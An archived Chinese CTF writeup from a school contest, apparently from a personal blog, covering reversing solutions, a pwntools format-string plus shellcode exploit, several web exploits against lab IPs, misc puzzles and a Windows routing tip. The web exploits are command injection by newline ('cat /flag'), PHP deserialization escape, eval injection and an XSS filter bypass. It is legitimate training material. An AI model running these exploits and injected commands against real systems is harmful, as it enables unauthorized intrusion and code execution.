---
title: 4.15 校内特长班赛 WP 复盘：逆向回老家、双网关路由分流与 Misc 杂项
author: tookiii
blog_name: 千里山中
blog_url: https://tookiii.me/
source_url: https://tookiii.me/posts/wp-2026-04-special-class-ctf
published_at: '2026-04-15'
archived_at: '2027-01-02'
category: 03-binary-reverse
tags: []
summary: 打完 4.15 校内特长班赛的完整复盘：四道逆向题（Voip、CrackMe3 魔改 RC4 爆破、c02easyre、c02reverse1）、一道格式化字符串 Pwn、五道 Web 基础题（agent 代打 + 事后补原理）、三道
  Misc，以及赛场上为了同时连实验室靶机内网和公网搞出来的 Windows 双网关静...
license: 版权归原作者所有
content_hash: sha256:ba1bb5165074a64546c9c9e5531a00f9040e9399e26d94b69500b62d87cd5396
---

> **原文标题**：4.15 校内特长班赛 WP 复盘：逆向回老家、双网关路由分流与 Misc 杂项
> **作者 / 博客**：tookiii（[千里山中](https://tookiii.me/)）
> **原文链接**：<https://tookiii.me/posts/wp-2026-04-special-class-ctf>
> **发布日期**：2026-04-15 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

>_📂 知识库目录树 (46)▸

>_KNOWLEDGE

展开/收起

[📚全部知识库索引46](/posts)

🚩CTF 安全笔记41

🌱入门历程9

[Python 入门与 C 对比小记](/posts/from-c-to-python-first-reverse-scripts "Python 学习：和 C 对比领悟到的一点小看法和这周的进度")[IDA 刷题入门与迷宫踩坑](/posts/ida-beginner-pitfalls-and-maze-extraction "这周刷了几道入门逆向题，顺便被 IDA 插件和迷宫折腾麻了")[安卓初见、Base64、TEA 与 RC4 动调](/posts/reverse-toolbox-upx-base64-rc4-android "这周开了不少新地图：安卓初见、UPX、Base64、TEA 倒灌和 RC4 动态调试")[去符号函数识别与数独逆向](/posts/stripped-binary-function-recognition "遇到一道去符号的题被震撼到了：靠代码骨架盲认常见函数，外加一道数独逆向")[手动 Patch、E8 偏移与 IDA 快捷键](/posts/ida-patching-e8-offset-and-shortcuts "被一道难度 1 的题按着摩擦了一整周：小端序、手动 Patch 机器码和我的 IDA 快捷键表")[ISCTF 复盘：PyInstaller 与 ESP 脱壳](/posts/isctf-pyinstaller-and-esp-unpacking "打完 ISCTF 坐牢一周的小复盘：PyInstaller 解包和 ESP 定律脱壳初体验")[输入缓冲区、大整数与 Z3 入门](/posts/z3-solver-and-input-buffer-notes "寒假第一周小记：getchar 输入缓冲区、大整数转十六进制和 Z3 求解器入门")[初识栈帧、SMC 与多线程逆向](/posts/week8-stack-frame-smc-and-cpp-reverse "开始刷攻防世界难度 2 了：初识栈帧、第一次 C++ 逆向、静态拆 SMC 和多线程消元")[8086 汇编起步与 secret-galaxy](/posts/week9-8086-asm-start-and-secret-galaxy "正式开始啃 8086 汇编基础，外加 secret-galaxy-300 和三道每日杂项")

🎯逆向体系13

[王爽《汇编语言》内存形状与主线](/posts/wangshuang-asm-memory-shape-and-core "先把内存的形状立起来：王爽《汇编语言》整书主线与底层速查笔记")[王爽汇编（一）：内存、段与栈](/posts/wangshuang-asm-part1-memory-segments-stack "王爽《汇编语言》笔记（一）：总线、分段内存形状、栈与多段程序")[王爽汇编（二）：寻址、调用与标志位](/posts/wangshuang-asm-part2-addressing-jmp-call-flags "王爽《汇编语言》笔记（二）：灵活寻址、转移原理、CALL/RET 与标志寄存器")[王爽汇编（三）：中断、端口与定址表](/posts/wangshuang-asm-part3-interrupts-ports-bios "王爽《汇编语言》笔记（三）：中断向量表、端口 CMOS、外中断与直接定址表")[学完汇编重看调试器与断点策略](/posts/relearning-debugger-after-assembly "学完了汇编，觉得得重新认识一下调试器：寄存器、常用指令与三类断点怎么选")[SMC、脱壳修 IAT 与反调试绕过](/posts/reverse-smc-unpack-iat-antidebug "逆向进阶整理（上）：SMC 自修改代码、脱壳修 IAT 与常规反调试绕过")[SEH、Shellcode 与 VM 骨架初探](/posts/reverse-seh-shellcode-and-vm-intro "逆向进阶整理（下）：SEH 异常隐藏控制流、Shellcode 与 VM 保护骨架")[VM 虚拟机保护逆向进阶](/posts/vm-protection-reverse-deep-dive "VM 虚拟机保护逆向进阶：手写极简栈 VM、Handler 混淆与追踪分析思路")[Android 正向开发与逆向视角](/posts/android-dev-to-reverse-notes "正向写了点 Android 之后回头看逆向：三层项目骨架与踩坑整理")[C++ 反汇编笔记（上）](/posts/cpp-assembly-data-types-and-memory "C++ 反汇编笔记（上）：数据类型、启动函数、流程控制与栈帧")[C++ 反汇编（中）：数组、结构体与 x64](/posts/cpp-assembly-scope-arrays-structs-x64 "C++ 反汇编笔记（中）：变量作用域、数组寻址、结构体对齐与 x64 调用约定")[C++ 反汇编（下）：对象与虚表](/posts/cpp-assembly-oop-this-vtable "C++ 反汇编笔记（下）：对象内存布局、this 指针、构造析构与虚表")

🛠️逆向实践1

[NW.js 整合包卡密验证分析](/posts/nwjs-key-vault-verification-analysis "一次真实的逆向排查：Princess Synergy 整合包卡密验证层的启动链溯源")

🔐密码学5

[密码算法逆向识别总纲](/posts/crypto-algorithm-recognition-guide "逆向里的密码算法识别总纲：先认轮廓，再抓魔改")[AES 与 DES：分组密码原理与逆向识别](/posts/aes-des "AES 与 DES：分组密码原理与逆向识别")[RC4 / ARC4 算法原理与逆向拆解](/posts/rc4 "RC4 / ARC4 算法原理与逆向拆解")[SM4 国密分组算法整理与逆向定位](/posts/sm4 "SM4 国密分组算法整理与逆向定位")[TEA 家族：TEA / XTEA / XXTEA 原理与逆向识别](/posts/tea-family "TEA 家族：TEA / XTEA / XXTEA 原理与逆向识别")

🌐Web 与杂项4

[日志指纹与 SSRF 流量分析实战](/posts/week8-forensics-logs-and-ssrf-pcap "寒假每日杂项与流量分析记：Apache 浏览器指纹、Brainfuck、图片修复和 SSRF 时间盲注")[Web 安全（上）：协议与信息收集](/posts/web-security-protocols-and-recon "Web 安全入门笔记（上）：HTTP/HTTPS 协议、基础靶场技巧与信息收集")[Web 安全（下）：SQL 注入与靶场复盘](/posts/web-security-sqli-and-xway-wp "Web 安全入门笔记（下）：SQL 注入核心原理、无回显思维与 XWAY 靶场复盘")[Wireshark 与 TCP/HTTP 抓包拆解](/posts/wireshark-tcp-http-packet-analysis "Wireshark 抓包实战拆解：从 DNS 解析到 TCP 握手、HTTP 响应与四次挥手")

🤖AI 安全1

[玩酒馆摸到的 AI 安全与协议逆向](/posts/llm-security-from-sillytavern "玩 AI 酒馆顺手摸到的安全边界：LLM 三大漏洞、生成参数与协议逆向")

🏆比赛与刷题 WP3

[4.15 特长班赛 CTF Writeup](/posts/wp-2026-04-special-class-ctf "4.15 校内特长班赛 WP 复盘：逆向回老家、双网关路由分流与 Misc 杂项")[初夏五道逆向实战 WP](/posts/wp-2026-06-five-reverse-challenges "初夏五道逆向实战 WP：ez_tea、de_Shell、brainfrick、v.AppImage 与 ezaim")[长城杯 2026 RE 题解](/posts/wp-2026-12-ccb-ciscn-prelim-reverse "2026 长城杯初赛 Reverse 题解：七道逆向与一扇差点推开的迷宫门")

✍️招新与命题官解4

[ZYPC×ADCTF 新生赛 RE & Mobile](/posts/wp-2026-freshman-reverse-mobile "ZYPC × ADCTF 2026 新生赛 Reverse & Mobile 官解与原理讲解")[ZYPC×ADCTF 新生赛 Misc & 音频](/posts/wp-2026-freshman-misc-audio "ZYPC × ADCTF 2026 新生赛 Misc 与音频隐写官解与格式讲解")[ZYPC-SEC 2026 一面官解](/posts/wp-2026-09-lab-first-interview "ZYPC-SEC 2026 招新「一面」完整官解与知识点讲解")[ZYPC-SEC 2026 二面官解](/posts/wp-2026-10-lab-second-interview "ZYPC-SEC 2026 招新「二面」逆向三题官解与 PE 原理讲解")

📚附录与速查2

[逆向速查：机器码与 ASCII 表](/posts/appendix-reverse-cheatsheet-ascii-opcodes "逆向常用速查表：x86 机器码、文件魔数、脚本随手记与完整 ASCII 表")[汇编一页速查卡](/posts/appendix-8086-x86-assembly-quickref "8086 / x86 汇编一页速查卡：公式、寄存器、条件跳转与中断端口")

🛠️开发与折腾5

⚡建站与工程1

[从零重造「千里山中」：一次推倒重来的建站、逆向与骨骼精修实录](/posts/building-senrizan-blog "从零重造「千里山中」：一次推倒重来的建站、逆向与骨骼精修实录")

🎧AI 音频翻唱2

[让喜多郁代开口唱歌：MSST、RVC 与 GPT-SoVITS 音频工作流折腾记](/posts/msst-rvc-gpt-sovits-audio-pipeline "让喜多郁代开口唱歌：MSST、RVC 与 GPT-SoVITS 音频工作流折腾记")[把 56.5GB 翻唱工作室搬上云端：Colab GPU 踩坑、波形破案与跨代 PK Seed-VC 实录](/posts/colab-cloud-rvc-msst-seedvc-debugging "把 56.5GB 翻唱工作室搬上云端：Colab GPU 踩坑、波形破案与跨代 PK Seed-VC 实录")

✨AI Agent & Bot1

[养一只会看气氛的「强化版喜多郁代」：我的 QQ AI Bot 半年架构演进记](/posts/qq-ai-bot-kita-evolution "养一只会看气氛的「强化版喜多郁代」：我的 QQ AI Bot 半年架构演进记")

🔧系统与驱动排障1

[合盖醒来锁死 60Hz ？九日控制变量法精彩追凶，应用层 1Hz 绝杀内核驱动 !](/posts/windows-60hz-sleep-lock-debugging "合盖醒来锁死 60Hz ？九日控制变量法精彩追凶，应用层 1Hz 绝杀内核驱动 !")

>_📑 本篇目录 (17)▸

- [一、Reverse（回老家了，最先看的就是逆向）](#一reverse回老家了最先看的就是逆向)
- [1. Voip：反调试障眼法 + 短字符串优化（SSO）](#1-voip反调试障眼法--短字符串优化sso)
- [2. CrackMe3：6 位数字 PIN 码 + 魔改 RC4 校验求和](#2-crackme36-位数字-pin-码--魔改-rc4-校验求和)
- [3. c02easyre：SSE 优化的 RC4 + 标准 Base64](#3-c02easyresse-优化的-rc4--标准-base64)
- [4. c02reverse1：dd 4 字节小端序排布](#4-c02reverse1dd-4-字节小端序排布)
- [二、Pwn 顺手记：格式化字符串泄露随机数 + RWX 段打 Shellcode](#二pwn-顺手记格式化字符串泄露随机数--rwx-段打-shellcode)
- [三、Web 顺手记：agent 代打，赛后补原理](#三web-顺手记agent-代打赛后补原理)
- [1. Robots：robots.txt 藏入口 + 换行符绕过命令注入黑名单（192.168.1.148）](#1-robotsrobotstxt-藏入口--换行符绕过命令注入黑名单1921681148)
- [2. PHP Filtered Unserialize：过滤后反序列化的字符串逃逸（192.168.1.149）](#2-php-filtered-unserialize过滤后反序列化的字符串逃逸1921681149)
- [3. Hidden Flag Header：flag 藏在 302 跳转的响应头里（192.168.1.233）](#3-hidden-flag-headerflag-藏在-302-跳转的响应头里1921681233)
- [4. web security：MD5 魔术哈希 + 数组绕过 + eval 执行点（192.168.1.123）](#4-web-securitymd5-魔术哈希--数组绕过--eval-执行点1921681123)
- [5. xss：黑名单单轮替换 → 双写绕过（192.168.1.243）](#5-xss黑名单单轮替换--双写绕过1921681243)
- [四、Misc（又回老家了，做出来三道）](#四misc又回老家了做出来三道)
- [1. c03_crc32：5 字节明文 CRC32 碰撞](#1-c03_crc325-字节明文-crc32-碰撞)
- [2. c03_seek：EXIF 元数据 + jpseek 隐写](#2-c03_seekexif-元数据--jpseek-隐写)
- [3. 李白：PNG 宽高修复](#3-李白png-宽高修复)
- [五、赛场彩蛋：用双网卡 + Windows 静态路由表，同时连内网靶机和公网！](#五赛场彩蛋用双网卡--windows-静态路由表同时连内网靶机和公网)
[← POSTS](/posts)/[🚩CTF 安全笔记](/posts?cat=ctf)/[🏆比赛与刷题 WP](/posts?cat=ctf%2Fwriteup)

CTF 安全笔记 / 比赛与刷题 WP·2026-04-15·约 25 分钟阅读

打完 4.15 校内特长班赛的完整复盘：四道逆向题（Voip、CrackMe3 魔改 RC4 爆破、c02easyre、c02reverse1）、一道格式化字符串 Pwn、五道 Web 基础题（agent 代打 + 事后补原理）、三道 Misc，以及赛场上为了同时连实验室靶机内网和公网搞出来的 Windows 双网关静态路由分流小技巧

[#Writeup](/posts?tag=Writeup)[#Reverse](/posts?tag=Reverse)[#Misc](/posts?tag=Misc)[#Windows](/posts?tag=Windows)

4 月 15 号的校内特长班赛打完了，一上来点开逆向区直接有种回老家的亲切感，把这次做出来的 **Reverse 四题、Pwn 一题、Web 五题、Misc 三题**，加上现场为了解决“内网打靶机但同时要连公网”折腾出来的 **Windows 双网卡静态路由分流方案** 一块整理成 WP 留个档

---

## 一、Reverse（回老家了，最先看的就是逆向）

### 1. `Voip`：反调试障眼法 + 短字符串优化（SSO）

一道控制台程序，进主函数 `sub_4020A0` 先看到程序动态加载 `ntdll.dll` 调用了两次 `ZwSetInformationThread`，第二个参数传了 `17`（对应枚举值 `ThreadHideFromDebugger`，用来让线程隐藏调试事件、卡死调试器）

……但是我们压根也不打算动态调试啊说是（直接静态往下翻！）

绕开前面 `MessageBeep` vs `MessageBoxW` 的伪装分支和 `ms_exc` 的 SEH 异常陷阱，直奔真正的核心校验函数 `sub_401FE0`：

- 里面使用了类似 C++ `std::string` 的短字符串优化（SSO）结构，明确限制输入总长度 **`v5 == 15` 字节**
- 外层用 `strstr` 校验必须包含 7 字节前缀 **`"TrustMe"`**
- 剩余 8 字节（`Src + 7`）送进 `strtol(String, nullptr, 10)` 转成十进制整数，要求结果严格等于 **`20161018`**

前缀 7 字节 + 后缀 8 字节刚好 15 字节，直接拼出 Flag：**`TrustMe20161018`**

### 2. `CrackMe3`：6 位数字 PIN 码 + 魔改 RC4 校验求和

Windows 对话框程序，跟进 `DialogFunc` 里的 `WM_COMMAND` / `WM_GETTEXT`：

1. **输入限制**：每一位必须落在 ASCII `48 ~ 57`（纯数字）且长度为 `6`，也就是说密钥空间只有 `000000 ~ 999999`（一百万种可能）
2. **魔改 RC4（`sub_401000`）**：前半段是标准 RC4 KSA，用 6 位数字密钥打乱 256 字节 S 盒；但后半段加密被魔改了——直接拿 `(S[255 - i] + S[i]) & 0xFF` 和 128 字节密文 `byte_406030` 逐字节异或
3. **求和校验（`sub_4010C0`）**：把解密出来的 128 字节无符号累加，总和等于 **`10617`** 即判定解密成功

总共才一百万种 6 位数字，根本不用费劲手推逆函数，直接写个 Python 爆破脚本一秒出 PIN：

```python
ida_chars = [
    0xF4, 0x12, 0x9D, 0x60, 0x45, 0xF8, 0x20, 0x6A, 0x6F, 0x67, 0x04, 0x71, 0xC0, 0x9B, 0x0C, 0x5A,
    0x1D, 0x18, 0x6C, 0x96, 0x69, 0x01, 0x1C, 0xF4, 0x7F, 0x28, 0x5A, 0xFB, 0x29, 0x07, 0x40, 0x8B,
    0xD3, 0xE1, 0xB1, 0x12, 0xFB, 0xCA, 0x7C, 0x89, 0xB9, 0x5A, 0x30, 0x70, 0x9D, 0x95, 0x2B, 0x95,
    0x3C, 0x8D, 0x2E, 0x45, 0xEF, 0x70, 0xC6, 0xA3, 0xB9, 0xB2, 0x5A, 0x63, 0x5F, 0x03, 0x33, 0xB8,
    0x64, 0x4A, 0x8F, 0xBC, 0xF7, 0x91, 0x69, 0x6A, 0x56, 0x2E, 0xD4, 0x6E, 0x82, 0x93, 0xE9, 0x76,
    0xDC, 0xA3, 0x6C, 0x5E, 0x6B, 0x72, 0x64, 0x37, 0xE7, 0x15, 0x17, 0xAC, 0x64, 0x78, 0xD5, 0x4A,
    0x60, 0x2D, 0xF0, 0x54, 0xA6, 0xF3, 0xE8, 0xE0, 0xE0, 0xB9, 0x8F, 0x85, 0x90, 0xE4, 0xEA, 0xD6,
    0xBB, 0xB7, 0x15, 0x9E, 0x2A, 0x44, 0xE7, 0x31, 0x63, 0xAC, 0x80, 0x6C, 0x34, 0x82, 0xE9, 0xCF,
]

for pin in range(1000000):
    key = f"{pin:06d}".encode('ascii')
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % 6]) & 0xFF
        S[i], S[j] = S[j], S[i]
    sum_val = sum(ida_chars[i] ^ ((S[255 - i] + S[i]) & 0xFF) for i in range(128))
    if sum_val == 10617:
        print(f"[+] 正确的 6 位 PIN 码: {pin:06d}")
        break
```

把跑出来的 6 位 PIN 填回弹窗，程序立刻解密并走通后续校验

### 3. `c02easyre`：SSE 优化的 RC4 + 标准 Base64

核心加密链一眼看清：`Input -> RC4 (8 字节小端 Key) -> Base64 -> 硬编码密文`

几个值得记的小观察：

- **迷惑点**：开头初始化 `0 ~ 255` S 盒时，编译器上了 SSE 向量指令（如 `_mm_add_epi32`）做循环展开加速，别被一堆 `_mm_` 吓住，本质就是填 `S[i] = i`
- **Key 提取**：`v37 = 0x706050403020100LL`，按小端序拆成 8 字节内存序列就是 `b"\x00\x01\x02\x03\x04\x05\x06\x07"`
- **码表确认**：去 `.rdata` 翻了一眼 `byte_402108`，标准 Base64 码表没换表（这是好事啊，虽然换了也没啥阻碍就是了）

Base64 解码再过一遍 RC4 即可还原明文：

```python
import base64

def rc4_decrypt(key, data):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    res = bytearray()
    for b in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        res.append(b ^ S[(S[i] + S[j]) % 256])
    return res

cipher_b64 = "s7ylqqrVhXnuYP9QV3nB49hls3ze+DhKVYv5O7wIOFximMxHAy3019V2"
rc4_key = b"\x00\x01\x02\x03\x04\x05\x06\x07"
print(rc4_decrypt(rc4_key, base64.b64decode(cipher_b64)).decode('utf-8'))
```

### 4. `c02reverse1`：`dd` 4 字节小端序排布

简单但很经典的内存排布考点：`main` 读入 39 字节逐位比对 `flag[i]`，点进 `.data` 段发现每个字符存成了 `dd`（4 字节 `int`），小端序下表现为 `66 00 00 00`、`6C 00 00 00`……每隔 4 字节取第 1 个有效字节连起来就行（其实肉眼直接都能读出来，顺手写段脚本显得帅一点哈哈）：

```python
raw_data = [
    0x66, 0x6C, 0x61, 0x67, 0x7B, 0x69, 0x74, 0x5F,
    0x69, 0x73, 0x5F, 0x76, 0x65, 0x72, 0x79, 0x5F,
    0x65, 0x61, 0x73, 0x79, 0x5F, 0x72, 0x65, 0x76,
    0x65, 0x72, 0x73, 0x65, 0x5F, 0x71, 0x75, 0x65,
    0x73, 0x74, 0x69, 0x6F, 0x6E, 0x7D,
]
print("".join(chr(i) for i in raw_data))
# flag{it_is_very_easy_reverse_question}
```

---

## 二、Pwn 顺手记：格式化字符串泄露随机数 + RWX 段打 Shellcode

之前队伍里的 Pwn 手跑路了，我被迫稍微补了点 Pwn 基础，结果这次一看到猜数游戏题（靶机 `192.168.1.43:9999`，Linux 64 位控制台程序）直接顺手就拿下了：

1. **真随机数 ≠ 不可泄露**：程序从 `/dev/urandom` 生成一个真随机数存进栈变量 `v7`，按理说根本猜不中；
2. **格式化字符串漏洞**：前面读用户名 `name`（限 6 字节）时直接用了不带格式串的 `printf(s)`——经典格式化字符串漏洞，测好栈偏移后发送 `%8$p` 即可精准把栈上这轮生成的 `v7` 十六进制原值打印出来；
3. **绕过校验**：程序执行 `if (v6 == v7)`，把泄露的十六进制转回十进制填进 `ans` 即可通过；
4. **RWX 段注入 Shellcode**：条件成立后程序“贴心地”用 `mmap` 开了一段权限为 7（可读可写可执行）的内存，`read` 允许写入最大 `0x200` 字节并直接强转指针执行 `((void (*)(void))dest)();`——没有任何限制，直接打入生成 `/bin/sh` 的机器码即可

极简思路：`%8$p` 探针拿到本轮随机数 → 发送正确答案 → 填充 comment → 贴入 Shellcode → 拿 Shell：

```python
from pwn import *

context.arch = 'amd64'
context.os = 'linux'

io = remote('192.168.1.43', 9999)

# 1. 泄露真随机数
io.sendafter(b"name: \n", b"%8$p\n")
leak_data = io.recvuntil(b",", drop=True).decode().strip()
v7_value = int(leak_data, 16)

# 2. 发送答案与评论绕过检查
io.sendlineafter(b"ans:", str(v7_value).encode())
io.sendafter(b"comment: \n", b"pwned\n")

# 3. 注入 Shellcode 并交互
io.send(asm(shellcraft.sh()))
io.interactive()
```

跑完直接拿到远程交互式 Shell，`cat flag` 收工：`flag{E4sy_Fmt_Str1ng_vU1n}`

---

## 三、Web 顺手记：agent 代打，赛后补原理

我们队 web 手是个人物，所以 web 我基本没怎么学——好在这次公告允许配合 AI，agent+skills 直接乱杀了一波，我在后面疯狂扣 666；赛后我把这几道题的原理重新过了一遍，整理在这留个档（靶机都是校内网段的本地实例，IP 开头 `192.168.1.*`）

### 1. `Robots`：robots.txt 藏入口 + 换行符绕过命令注入黑名单（192.168.1.148）

首页只有一句 `Find me!`，翻 `robots.txt` 直接翻出隐藏页面：

```
User-agent: *
Disallow:1af3223f1176293c.php
```

该页面接收 `ip` 参数并直接拼接进 `shell_exec('ping -c 1 ' . $target)`；源码里的黑名单替换掉了 `` & ; | - $ ( ) ` ``  和 `||`，唯独没处理换行符——`%0A` 直接拼接第二条命令：

```python
import re
import requests

base = "http://192.168.1.148"

# 先从 robots.txt 提取隐藏路径
robots = requests.get(f"{base}/robots.txt", timeout=5).text
path = re.search(r"Disallow:(\S+)", robots).group(1)

# 换行绕过黑名单，追加 cat /flag
payload = "127.0.0.1\ncat /flag"
resp = requests.get(f"{base}/{path}", params={"ip": payload}, timeout=5).text
print(re.search(r"(flag\{[^}]+\})", resp).group(1))
# flag{F1B5284149D5D194D4BCD126FEA94684}
```

### 2. `PHP Filtered Unserialize`：过滤后反序列化的字符串逃逸（192.168.1.149）

源码直接泄露，核心是经典的“过滤后反序列化”问题：先 `serialize()`、再删除 `abc|zxhh`、最后 `unserialize()`——过滤发生在序列化之后，长度标记还是旧值、内容却变短了，于是产生长度错位：

```php
$new = filter(serialize($login));
$last = unserialize($new);
if ($last['money'] < 1000) {
    echo "You need more money";
} else {
    echo file_get_contents('flag.php');
}
```

思路：`name` 里塞一段恰好能被删干净的填充串，把序列化串“吃短”造成错位；`pwd` 里塞伪造好的序列化片段，最终让反序列化结果里长出 `money => "1000"`：

```python
from urllib.parse import quote
from urllib.request import urlopen
import re

def removable(n: int) -> str:
    # 拼一段长度恰好为 n、全部由可被过滤串组成的填充
    for b in range(n // 4, -1, -1):
        rem = n - 4 * b
        if rem % 3 == 0:
            return "zxhh" * b + "abc" * (rem // 3)
    raise ValueError(f"cannot build removable string of length {n}")

pwd = '";s:1:"a";s:1:"b";s:5:"money";s:4:"1000";}'
prefix = f'";s:3:"pwd";s:{len(pwd)}:"'
name = removable(len(prefix))

url = "http://192.168.1.149/?name=" + quote(name) + "&pwd=" + quote(pwd)
with urlopen(url, timeout=10) as response:
    body = response.read().decode("utf-8", "replace")

print(re.search(r"flag\{[^}]+\}", body).group(0))
# flag{2351A144F2F5648701BA783CCCAFED68}
```

服务端会把过滤后的序列化结果回显出来，可以直观验证错位是否成功：

```
a:3:{s:4:"name";s:18:"";s:3:"pwd";s:42:"";s:1:"a";s:1:"b";s:5:"money";s:4:"1000";}
```

### 3. `Hidden Flag Header`：flag 藏在 302 跳转的响应头里（192.168.1.233）

页面提示 flag 在 `flag.php`，但直接访问只会落到 `Not Found`——因为程序先返回一个 `302`、把 flag Base64 后塞进自定义响应头，再把客户端重定向到 `404.php`，普通浏览器视角永远只看到假报错页：

```http
HTTP/1.1 302 Found
Flag: ZmxhZ3s0MjliZDA4NzEyNTJiOGZmMjYzZGM3NGE0NzZiN2FhNX0=
location: 404.php
```

```python
from base64 import b64decode
import requests

r = requests.get("http://192.168.1.233/flag.php", allow_redirects=False, timeout=10)
print(b64decode(r.headers["Flag"]).decode())
# flag{429bd0871252b8ff263dc74a476b7aa5}
```

### 4. `web security`：MD5 魔术哈希 + 数组绕过 + eval 执行点（192.168.1.123）

访问 `/?52384=1` 触发 `show_source(__FILE__)` 直接泄源码，三个考点串成一条链：

1. `md5($_GET['a']) == md5('s155964671a') && substr($_GET['a'],-1) == 8`——`s155964671a` 的 MD5 是 `0e3427...` 形式的“魔术哈希”（`0e` 开头在弱比较 `==` 下被当成科学计数法的 0），而 `240610708` 的 MD5 同样 `0e` 开头且末位恰好是 `8`，条件直接成立
2. `preg_match("/goodjob/", $_GET['b']) === FALSE && strpos($_GET['b'], 'goodjob') !== FALSE`——传数组 `b[]=goodjob`，`preg_match()` 返回 `FALSE`，而 `strpos()` 处理数组后并非 `FALSE`，两个条件同时满足
3. `@eval("var_dump($text);")`——传 `d=$flag`，实际执行的就成了 `var_dump($flag);`，直接把 flag 变量打印出来

```python
import re
import urllib.parse
import urllib.request

params = [("a", "240610708"), ("b[]", "goodjob"), ("d", "$flag")]
url = "http://192.168.1.123/?" + urllib.parse.urlencode(params)
with urllib.request.urlopen(url, timeout=10) as resp:
    body = resp.read().decode("utf-8", "ignore")

m = re.search(r"flag\{([^}]+)\}", body)
print("flag{" + m.group(1) + "}")
print("nsfocus{" + m.group(1) + "}")
# nsfocus{1462b4dc702ee008fcb1dceae2cb7f3e}
```

### 5. `xss`：黑名单单轮替换 → 双写绕过（192.168.1.243）

`keyword` 参数被反射进 `<input value="...">` 属性，服务端不做转义而是单轮删除“危险字符串”（`onfocus` 被删成 `focus`、`script` 直接没了），题目页面还贴心提示了 `double`——**双写绕过**：`oonnfocus` 删一轮后变回 `onfocus`，`aalertlert` 变回 `alert`

payload：`" autofocus oonnfocus=aalertlert() x="`，过滤后页面留下：

```html
<input name=keyword  value="" autofocus onfocus=alert() x="">
```

输入框自动获得焦点，`onfocus=alert()` 立刻触发；页面加载的 `/js/IE8.js` 重写了 `window.alert`——不弹框，而是显示一个硬编码 key，把其中 `\x..` 十六进制串解出来就是最终答案：

```python
import re
import requests

BASE = "http://192.168.1.243"
PAYLOAD = '" autofocus oonnfocus=aalertlert() x="'

r = requests.get(f"{BASE}/level.php", params={"keyword": PAYLOAD}, timeout=10)
# 过滤后应残留：<input name=keyword value="" autofocus onfocus=alert() x="">
assert "autofocus onfocus=alert()" in r.text

js = requests.get(f"{BASE}/js/IE8.js", timeout=10).text
hex_bytes = re.findall(r"\\x[0-9a-fA-F]{2}", js)
decoded = bytes.fromhex("".join(x[2:] for x in hex_bytes)).decode()
print(decoded.split("Key: ", 1)[1])
# bda485d12e1t15l0
```

---

## 四、Misc（又回老家了，做出来三道）

### 1. `c03_crc32`：5 字节明文 CRC32 碰撞

ZIP 里三个 `key` 文件大小全都只有 **5 字节**，且提示密码是大写字母，ZIP 目录直接暴露了各自的 CRC32：

- `key1.txt`: `53A610F4`
- `key2.txt`: `0F9C4BBD`
- `key3.txt`: `0AAE6F9E`

5 位大写字母搜索空间只有 265=11,881,37626^5 = 11,881,376265=11,881,376，Python 直接 `itertools.product` 暴力碰撞秒出三段密钥再解压：

```python
import itertools, string, zlib, zipfile

targets = {0x53A610F4: "key1", 0x0F9C4BBD: "key2", 0x0AAE6F9E: "key3"}
found = {}
alphabet = string.ascii_uppercase.encode()

for tup in itertools.product(alphabet, repeat=5):
    s = bytes(tup)
    crc = zlib.crc32(s) & 0xFFFFFFFF
    if crc in targets and targets[crc] not in found:
        found[targets[crc]] = s.decode()
        if len(found) == 3:
            break

password = (found["key1"] + found["key2"] + found["key3"]).encode()
print("password =", password.decode())  # HLKIDWTJRSSRTGE
with zipfile.ZipFile("crc32.zip") as zf:
    print(zf.read("flag/FLAG.txt", pwd=password).decode())
# flag{19c122b00447f21a2938e2602d53ceab}
```

### 2. `c03_seek`：EXIF 元数据 + `jpseek` 隐写

看题名认出对应 `jpseek` 工具，先丢随波逐流扫一遍元数据，在 EXIF 字段里直接翻出三段拼起来的密码提示：

- `Image XPTitle`: `pass`
- `Image XPSubject`: `is`
- `Image XPComment`: `zzzzzZZZZZ`

拿 `zzzzzZZZZZ` 当口令跑 `jpseek` 解出隐藏文件，flag 稳稳躺在里面：`flag{d2e959bd43a6dd908477ea06fc330f7d}`

![使用 jpseek 提取隐藏文件拿到 flag](./images/01.webp)

### 3. `李白`：PNG 宽高修复

扔进随波逐流扫到图片高度被截断，修复宽高后底部的 flag 直接现形：

![修复图片高度后显现的 flag](./images/02.webp)

---

## 五、赛场彩蛋：用双网卡 + Windows 静态路由表，同时连内网靶机和公网！

这次比赛公告允许配合 AI 工具（Web 方向几道基础题的完整复盘单独整理在第三节了），现场最卡人的反而是个网络工程问题：**实验室靶机在纯内网，连上实验室 WiFi 就上不了公网，来回切网巨折磨！**

![赛场同时打通内网与公网环境记录](./images/03.webp)

想起以前用 Radmin 时在 `ipconfig` 里见过双路由表，我当场捣鼓出了一套**零管理员权限改造服务端、纯本机双网关分流**的办法，特别好用，记下来以后打内网线下/校内赛随时能掏出来：

1. **物理双网并行**：电脑 WiFi 连实验室靶机内网（网关比如 `192.168.3.1`），同时手机开 **USB 网络共享**插电脑上（走独立虚拟网卡，不和 WiFi 抢信道，网关比如 `10.172.253.168`——蓝牙也想过，带宽太拉跨直接 pass）
2. **核心原理（跃点数 Metric 与精准网段分流）**：
   - Windows 发包走哪个网卡，一看**路由前缀谁更精确**，二看**跃点数（Metric）谁更小**
   - 核对一下手机热点网段（`10.x.x.x`）和实验室靶机内网（`192.168.x.x`）完全不重叠，直接给管理员 PowerShell 敲三条 `route` 命令，把 `192.168.0.0/16` 全部锁死走内网网关、其余全部公网默认流量锁死走手机热点：

```powershell
# 1. 清空原有默认路由，防止双默认网关打架
route delete 0.0.0.0

# 2. 所有公网流量统一走手机 USB 热点网关（metric 10）
route add 0.0.0.0 mask 0.0.0.0 10.172.253.168 metric 10

# 3. 所有 192.168.*.* 靶机子网流量锁死走实验室 WiFi 内网网关（更精确且 metric 5 优先级更高）
route add 192.168.0.0 mask 255.255.0.0 192.168.3.1 metric 5
```

回车敲完，浏览器查公网资料和终端连 `192.168.*` 内网靶机彻底丝滑并行，不用再反复拔线切 WiFi 了！*(注意下次换网络时把上面两个网关 IP 换成自己 `ipconfig` 里查到的实际网关就行)*

[← PREV

